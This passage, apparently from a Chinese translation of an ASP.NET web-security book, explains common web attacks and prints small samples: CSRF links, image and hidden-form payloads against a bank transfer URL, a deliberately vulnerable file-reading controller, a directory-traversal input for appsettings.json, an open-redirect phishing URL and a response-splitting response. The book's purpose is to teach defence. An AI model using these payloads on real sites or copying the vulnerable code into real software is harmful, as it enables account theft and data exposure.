BeEF 将帮助您做的另一件事是，在用户不知情或不同意的情况下，代表执行某些操作的用户提交请求。想知道怎么做吗？继续读！

## 跨站点请求伪造(CSRF)

简而言之，跨站点请求伪造或 CSRF 攻击是指攻击者利用用户的会话，在用户不知情或不同意的情况下代表用户发出请求。这是一个非常简单的 CSRF 攻击的例子。

```cs
<a href="https://bank.com/transfer?toAccount=123456&↲
  amount=1000">Win a Free iPad!</a>

Listing 5-23Very simple CSRF attempt
```

清单 [5-23](#PC23) 是怎么回事？

1.  用户看到一个链接(在电子邮件或恶意网站中),上面写着“赢取免费 iPad！！!"

2.  用户点击了这个链接，它向 `bank.com` 发送了一个向黑客的银行账户转账 1000 美元的请求。

就这样。澄清一下，要使这种攻击奏效，有三件事必须是真的:

1.  用户必须已经登录。如果是，浏览器可以自动发送认证令牌和请求。

2.  站点允许 `GET` 请求进行如此敏感的操作。这可能是因为 web 开发人员错误地允许 `GET` 请求或允许值隐藏。

3.  用户单击链接开始该过程。

为了省去用户实际点击链接的麻烦，攻击者可以通过将 URL 放入图像中来触发浏览器发出相同的 `GET` 请求，如清单 [5-24](#PC24) 所示。

```cs
<img src="https://bank.com/transfer?toAccount=123456&↲
  amount=1000" />

Listing 5-24CSRF without user intervention
```

对于不允许 `get` 的端点，您可以只使用一个表单，如清单 [5-25](#PC25) 所示。

```cs
<form action=" https://bank.com/transfer?toAccount=123456&↲
  amount=1000">
  <input type="hidden" name="toAccount" value="123456" />
  <input type="hidden" name="amount" value="1000" />
  <button>Win a FREE iPad!!!</button>
</form>

Listing 5-25Simple CSRF attempt via a form
```

跳过用户干预在这里也相对容易。您可以编写一些 JavaScript 代码，在页面加载完成后提交这个表单。(如果您真的需要，我会让您来编写代码。)

### 绕过反 CSRF 的防御

阻止 CSRF 攻击的最好方法是证明任何帖子都是用户正常浏览的结果。也就是说，任何 `POST` 都遵循 `GET`，因为用户请求一个页面，填写一个表单，然后提交它。困难之处在于，由于 Web 是无状态的，作为开发人员，您将令牌存储在哪里，以便验证您获得的值呢？换句话说，作为开发人员，您必须将令牌存储在某个地方，以便验证用户发回的内容。将令牌存储在会话或数据库中当然是一种选择，但这需要相对大量的配置工作。

进入 *双提交 Cookie 模式*。双提交 cookie 模式表示可以将令牌存储在两个地方:表单中的隐藏字段，以及 Cookie 或其他头中。理论是，如果表单字段和标题是相同的，并且黑客无法访问标题，因此他们看不到 cookie，那么请求一定是对 `GET` 的响应。

Note

在这种情况下，需要使用 *httponly* 属性来添加 cookie，这将使黑客无法使用任何 JavaScript 来查找并返回 cookie。

问题是:只要黑客知道 cookie 的 *名称* 是什么——他们可以通过提交表单并检查“有效”请求中的流量来获得——他们就可以从隐藏字段中提取值，添加 cookie，然后提交表单。在这种情况下，服务器看到值是相同的，并认为请求是有效的。

幸运的是，我们。NET 做了一些比这更复杂的事情，使得 CSRF 攻击变得更加困难。我们将在本书的后面讨论这一点，以及如何使 CSRF 保护变得更好。

## 操作系统问题

真正的操作系统安全是一个独立的研究领域。有很多资料会告诉你如何保护你最喜欢的操作系统。相反，我想关注的是通常通过网站对操作系统的攻击。

### 目录遍历

目录遍历是指黑客访问服务器上您不想暴露的文件的能力。要了解这是如何发生的，让我们看一个漏洞自助的例子。第一，前端。

```cs
@{
    ViewData["Title"] = "File Inclusion";
}
@model AccountUserViewModel

<partial name="_Menu" />
<div class="attack-page-content">
  <h1>@ViewData["Title"]</h1>
  <p>This page loads files in an unsafe way.</p>

  <form action="/Miscellaneous/FileInclusion" method="post">
    <div>
      <label asp-for="SearchText">
        Select a product below to see more information:
      </label>
      <select asp-for="SearchText">
        <option value="babyfoods.txt">Baby Foods</option>
        <option value="baked.txt">Baked Products</option>
        <option value="beef.txt">Beef Products</option>
        <option value="beverages.txt">Beverages</option>
        <option value="breakfastcereals.txt">
          Breakfast Cereals
        </option>
        <option value="cerealgrains.txt">
          Cereal Grains and Pasta
        </option>
      </select>
      <button type="submit">Search!</button>
    </div>
  </form>
  <div>@ViewBag.FileContents</div>
</div>

Listing 5-26Front end for a page vulnerable to Directory Traversal attacks
```

清单 [5-26](#PC26) 中的页面允许用户在下拉列表中选择一个项目，这将把一个文件名发送回服务器。控制器方法获取文件的内容并将其添加到 `@ViewBag.FileContents`。

如果您正在检查代码的安全漏洞，下拉选项都以“.”结尾。`txt` 是一个巨大的警告信号，表明不安全的文件处理正在发生。事实上，文件是不安全处理的，正如我们在清单 [5-27](#PC27) 中看到的。

```cs
[HttpPost]
public IActionResult FileInclusion(AccountUserViewModel model)
{
  var fullFilePath = _hostEnv.ContentRootPath +
                      "\\wwwroot\\text\\" + model.SearchText;
  var fileContents = System.IO.File.ReadAllText(fullFilePath);
  ViewBag.FileContents = fileContents;

  return View(model);
}

Listing 5-27Controller method for page vulnerable to Directory Traversal attacks
```

表面上，您可能认为这段代码只接受文件名，在服务器上的特定文件夹中查找具有该名称的文件，读取内容，然后将内容添加到页面中。但是请记住"..\ "告诉文件路径上移一个文件。那么，如果攻击者发送“..\..\appsettings.json "而不是下拉选项之一？您猜对了，攻击者可以看到您在配置中的任何设置，包括数据库连接字符串和您可能拥有的任何其他秘密。



除了读取配置文件，不难想象攻击者试图输入更多的指令来上移一个文件夹，然后进入`C:\windows`来读取服务器上的各种文件。

## 远程和本地文件包含

远程文件包含(RFI)和本地文件包含(LFI)都类似于目录遍历，因为攻击者能够在您的服务器上找到文件。RFI 和 LFI 都更进一步，当黑客能够在你的服务器上执行他们选择的文件时就会发生。主要区别在于，LFI 涉及已经在服务器上的文件，而 RFI 涉及已经上传到服务器上的文件。

如果您在网上寻找这两种情况的例子，您可能会发现 PHP 中的这种漏洞比`.NET`中的多得多。这也是因为这种攻击在 PHP 中比在`.NET`中更容易实现。不过，您应该注意这一点，因为您很可能使用批处理脚本或 PowerShell 调用外部应用，如果编写得不好，这两者都可能被劫持来执行代码。

## 操作系统命令注入

另一种攻击是操作系统命令注入，正如您可能猜到的那样，这是一个漏洞，攻击者可以在您的服务器上执行操作系统命令。像 RFI 一样，这在不太安全的语言中比在`.NET`中更容易实现。但是从您的网站启动任何进程时都要非常小心，尤其是使用批处理或 PowerShell 脚本时。

## 文件上传和文件管理

虽然让用户能够上传文件本身并不是一个漏洞，但几乎可以肯定地说，绝大多数允许用户上传文件的网站并不安全。虽然 LFI 不是一个大问题`.NET`和其他语言一样，仍然有一些与文件相关的攻击需要注意:

*   **拒绝服务**:如果你允许大文件上传，攻击者可能会试图上传一个服务器无法处理的非常大的文件，导致你的网站瘫痪。

*   **LFI**:能够上传恶意文件到你的服务器会导致一个更严重的漏洞，如果攻击者能够使用或执行那个文件的话。

*   **GIFAR**:`GIFAR`是一个既是有效`GIF`又是有效`JAR` (Java Archive)的文件，10 年前，攻击者能够利用`GIFAR`窃取凭证。 <sup>[8](#Fn8)</sup> 从那以后，攻击者就可以结合其他文件类型， <sup>[9](#Fn9)</sup> 让攻击者更容易绕过一些防御。

幸运的是，有一些方法可以减轻这些攻击，我将在本书的后面向您展示。

**Caution**

文件上传还有另一个问题，本质上不是攻击，但是需要注意。在我变得聪明并在不同的服务器上存储文件之前，我的网站因为驱动器空间不足而关闭，因为我没有注意上传的文件数量。是的，复数“网站”的意图。所以，一定要把你的文件放在不同于你的网络服务器的服务器上，并且记录下你还剩多少空间。当你的网站关闭时，试图进入一个空间不足的服务器并不好玩。

## 其他注射类型

一旦了解了注入的工作原理，就很容易想象如何将代码注入到其他语言中，比如 XML、XPath 或 LDAP。我在上一章中提到的 XML 外部实体或 XXE 可以被认为是另一种类型的注入。我不会在这里进行更多的举例，但是我希望你明白这个意思。

## 点击劫持

我在第 4 章谈到标题时简单提到了这一点，但是攻击者可以在他们的`<iframe>`中加载你的站点，然后用不同的用户界面隐藏它。例如，假设我想在你的网站上发垃圾邮件，提供购买我的书的链接。我会创建一个网站，在你的上面有一个用户界面，覆盖你的“评论”按钮，我可以放一个按钮，上面写着“点击这里，赢得一个免费的 iPad！”。点击这个链接的用户会认为他们在参加一个竞赛，但实际上他们点击的是你网站上的一个按钮，这个按钮会发布一个带有购买我的书链接的评论。

## 未验证的重定向

在`ASP.NET`的所有版本中，当您尝试访问需要认证但未登录的页面时，默认功能是将您重定向到登录页面。但是为了提高可用性，这款应用会将你重定向回你试图查看的页面。以下是整个过程:

1.  用户试图查看需要认证的页面，如 [`www.bank.com/account`](http://www.bank.com/account)。

2.  应用发现用户没有登录，因此将用户重定向到登录页面，并附加“`?returnUrl=%2Faccount`”到 URL 的末尾。

3.  用户输入他们的用户名和密码，由服务器验证是否有效。

4.  服务器将用户重定向到“`/account`”，这样用户就可以继续他们试图做的事情。

正如我提到的，这是非常标准的。但是如果服务器在重定向用户之前没有验证路径是否正确呢？这是一个非常容易实现的攻击场景:

1.  攻击者向用户发送一封网络钓鱼电子邮件，声称他们的银行帐户有问题，他们需要单击电子邮件中的链接来立即验证他们的帐户。

2.  受过网络钓鱼攻击训练的用户查看 URL 以验证银行域是正确的(但忽略查询字符串)，并点击该 URL: [`https://bank.com/login?returnUrl=https://benk.com/login`](https://bank.com/login?returnUrl=https://benk.com/login)。

3.  用户登录到他们的账户，然后被重定向到 [`https://benk.com/login`](https://benk.com/login)，一眼看上去就像他们的登录页面。

4.  用户认为只是登录过程中出现了一些奇怪的小故障，于是登录了假冒的“`benk.com`”网站，向黑客提供了用户的用户名和银行账户密码。

5.  然后，黑客的网站将用户重定向回正确的银行网站，由于用户在步骤 3 中正确登录，因此可以查看他们的帐户，而不会出现任何问题。

这次攻击是由*未经验证的重定向*带给您的。你不应该盲目地接受用户输入，简单地将用户重定向到没有任何检查或保护的页面，否则你会让你的用户遭受网络钓鱼攻击(或者更糟)。

## 会话劫持

当满足以下三个条件之一时，会话劫持(即窃取他人的会话令牌)就很常见:

1.  会话或用户令牌是连续的和/或容易猜测的。

2.  会话或用户令牌存储在查询字符串中，使得黑客很容易通过网络钓鱼攻击劫持不同用户的会话。

3.  会话或用户令牌被重用。

`ASP.NET`不容易猜到的令牌，他们用安全`cookies`存储令牌，所以前两个问题都不适用。用户令牌是特定于用户的，会话令牌的生成方式使得它们很难重新创建，所以这里没有问题，对吗？

不幸的是，正如您从上一章回忆起的以及在后面的章节中看到的，`ASP.NET`处理会话和用户令牌的方式存在一些相当大的问题。对于不存储大量敏感信息的站点，您也许可以使用默认的用户令牌处理机制；如果你要储存 PII、PAI 或 PHI，你会想要更坚固的东西。

**Caution**

稍后，我将向您展示用户令牌处理在`ASP.NET`是如何不安全的，以及如何修复它。但是`ASP.NET Core`的会话处理更糟糕。会话令牌是根据*浏览器*会话创建的，而不是根据*用户*会话创建的。这是什么意思？如果一个用户登录到您的站点，生成一个会话，然后注销，那么第二个用户登录到该站点(或者不登录，严格来说没有必要)，并且可以访问为第一个用户存储的**任何和所有**会话数据。我将在本书的后面向您展示如何解决这个问题，但同时，**不要在会话**中存储任何敏感数据。永远不会。

## 安全问题大多在 ASP.NET 得到解决

虽然有几个安全问题在`ASP.NET`已经基本得到缓解，但是有几个问题您可能根本不需要太担心。但是，您应该知道这些问题存在的原因如下:

1.  您可能需要为一些特殊的功能创建您自己版本的内置功能，并且您应该了解这些漏洞以避免它们。

2.  在第 9 章中，我将向你展示`ASP.NET`是如何忽视这些攻击的。一方面，如果这些攻击被忽略，那么它们就不会成功。但另一方面，你难道不应该想知道是否有人试图闯入你的网站吗？

### 动词篡改

到目前为止，当谈到请求时，我指的是两种类型之一:GET 或 POST。正如我前面简要提到的，还有其他几种类型可供您使用。旧的 web 服务器在处理带有意外动词的请求时会有困难。举一个常见的例子，服务器在运行 GET 请求时可能会强制进行认证，但是在通过 HEAD 运行相同的请求时可能会绕过认证。然而，我不知道`ASP.NET`有任何与动词篡改相关的可利用的漏洞。

### 响应分裂

如果黑客能够在你的标题中加入换行符/回车符，那么你的网站就容易受到*响应分裂*的攻击。以下是它的工作原理:

1.  攻击者提交一个他们知道将放入您的头(通常是一个 cookie)中的值，该值包括回车/换行字符，设置内容长度，以及他们想要的任何内容。

2.  您将这些值添加到 cookie 中，cookie 将它们添加到标题中。

3.  用户看到的是黑客的内容，不是你的。

以下是该响应的样子，攻击者的文本以粗体显示。

```cs
HTTP/1.1 200 OK
<<redacted>>
Set-Cookie: somevalue=blue\r\n
Content-Length: 500\r\n
\r\n
<html>
<<attacker's content here which the user sees>>
</html>
(500 characters later)
<<your original content, ignored by the browser>>

Listing 5-28Hypothetical response splitting attack response
```


我试图将清单`5-28`中的漏洞引入ASP.NET Core漏洞库，但发现我必须拥有自己的`Kestrel`修改版才能做到这一点。这应该不是你需要担心的事情，除非你修改了`Kestrel`。(请不要这样做。)

### 参数污染

*参数污染*指的是一个漏洞，如果web服务器遇到意外的参数，如重复的查询字符串关键字，应用会以意外的方式运行。想象一个场景，删除一个用户可以在这样的URL中完成: `https://your-site.com/users/delete?userId=44`。如果您的站点容易受到参数污染，如果攻击者能够附加到这个URL，他们可以这样做: `https://your-site.com/users/delete?userId=44&userId=1`，并让您删除ID为“1”的用户。

默认情况下，当ASP.NET遇到这种情况时，它保持第一个值，这是更安全的路线。一个更好的解决方案是失败关闭拒绝请求，因为这可能很危险，但是现在我们需要满足于只接受第一个值的适当解决方案。

## 业务逻辑滥用

本章中我要讨论的最后一个话题是业务逻辑滥用。业务逻辑滥用是一个很难在一本书中涵盖的话题，因为它不仅包含了广泛的问题，而且大多数问题都是特定于特定的web应用的。我们之前已经讨论过其中的一些问题，例如确保不要在隐藏字段中存储私人信息，或者不要期望用户更改查询字符串来尝试访问不在他们列表中的对象。还有其他的，比如在允许用户访问你的网站之前不执行用户协议，或者允许用户通过定期删除cookie来绕过页面浏览限制。

除了说“不要相信用户的输入”，你能做的最好的事情就是雇人尝试侵入你的网站，试图找到这些问题。稍后我会给你一些粗略的指导方针，告诉你在外部渗透测试中应该寻找什么，因为有很多不太熟练或不道德的渗透测试人员。

## 摘要

在这一章中，我深入探讨了针对您网站的攻击，认为您对攻击的工作原理了解得越多，您就能越好地设计防御措施。

您现在应该对网站安全有了扎实的了解。虽然还有更多的东西需要学习，但是您现在已经准备好开始学习如何在您的网站中实施针对这些攻击的防御措施了。

<aside aria-label="Footnotes" class="FootnoteSection" epub:type="footnotes">Footnotes

[1](#Fn1_source) `https://beefproject.com/`

[2](#Fn2_source) `https://github.com/ScottNorberg-NCG/VulnerabilityBuffet/blob/master/AspNetCore/NCG.SecurityDetection.VulnerabilityBuffet/Controllers/SQLController.cs`

[3](#Fn3_source) `http://sqlmap.org/`

[4](#Fn4_source) `https://github.com/ScottNorberg-NCG/VulnerabilityBuffet/blob/master/AspNetCore/NCG.SecurityDetection.VulnerabilityBuffet/Controllers/AuthOnlyController.cs`

[5](#Fn5_source) `https://twitter.com/0xInfection/status/1213805670996168704?s=20`

[6](#Fn6_source) `https://github.com/ScottNorberg-NCG/VulnerabilityBuffet/blob/master/AspNetCore/NCG.SecurityDetection.VulnerabilityBuffet/Views/XSS/JQuery.cshtml`

[7](#Fn7_source) `https://github.com/beefproject/beef/wiki/BeEF-modules`

[8](#Fn8_source) `https://www.infoworld.com/article/2653025/a-photo-that-can-steal-your-online-credentials.html`

[9](#Fn9_source) `http://www.cse.chalmers.se/~andrei/ccs13.pdf`

[10](#Fn10_source) `https://resources.infosecinstitute.com/http-verb-tempering-bypassing-web-authentication-and-authorization/`
</aside>